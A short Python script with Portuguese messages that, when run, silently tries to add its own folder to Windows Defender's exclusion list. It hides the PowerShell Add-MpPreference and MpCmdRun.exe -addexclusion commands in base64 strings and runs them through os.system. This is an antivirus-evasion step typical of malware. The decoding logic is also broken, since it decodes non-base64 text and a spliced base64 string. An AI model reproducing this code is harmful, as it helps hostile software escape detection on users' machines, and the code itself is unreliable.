import os
import sys
import base64
import unidecode

def decode_and_execute(command):
    decoded_command = base64.b64decode(command).decode('utf-8')  # Change 'ascii' to 'utf-8'
    os.system(decoded_command)

def add_exclusion_path(path):
    try:
        powershell_command = 'cG93ZXJzaGVsbCBBZGQtTXBQcmVmZXJlbmNlIC1FeGNsdXNpb25QYXRoIA=='
        powershell_exe = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
        
        # Remove or replace non-ASCII characters from the path
        ascii_path = unidecode.unidecode(path)
        
        decode_and_execute(f'"{powershell_exe}" "{powershell_command}" "{ascii_path}"')
        print(f"[!] Exclusão adicionada para o caminho: {ascii_path}")
    except Exception as e:
        print(f"[!] Erro ao adicionar exclusão pelo PowerShell: {e}")
        try:
            cmd_command = 'QzpcXFByb2dyYW0gRmlsZXNcXFdpbmRvd3MgRGVmZW5kZXJcXE1wQ21kUnVuLmV4ZQ==IC1hZGRleGNsdXNpb24gLXBhdGgg'
            
            # Remove or replace non-ASCII characters from the path
            ascii_path = unidecode.unidecode(path)
            
            decode_and_execute(cmd_command + f'"{ascii_path}"')
            print(f"[!] Exclusão adicionada para o caminho: {ascii_path}")
        except Exception as e:
            print(f"[!] Erro ao adicionar exclusão pelo CMD: {e}")

script_dir = os.path.dirname(os.path.abspath(sys.argv[0]))
add_exclusion_path(script_dir)
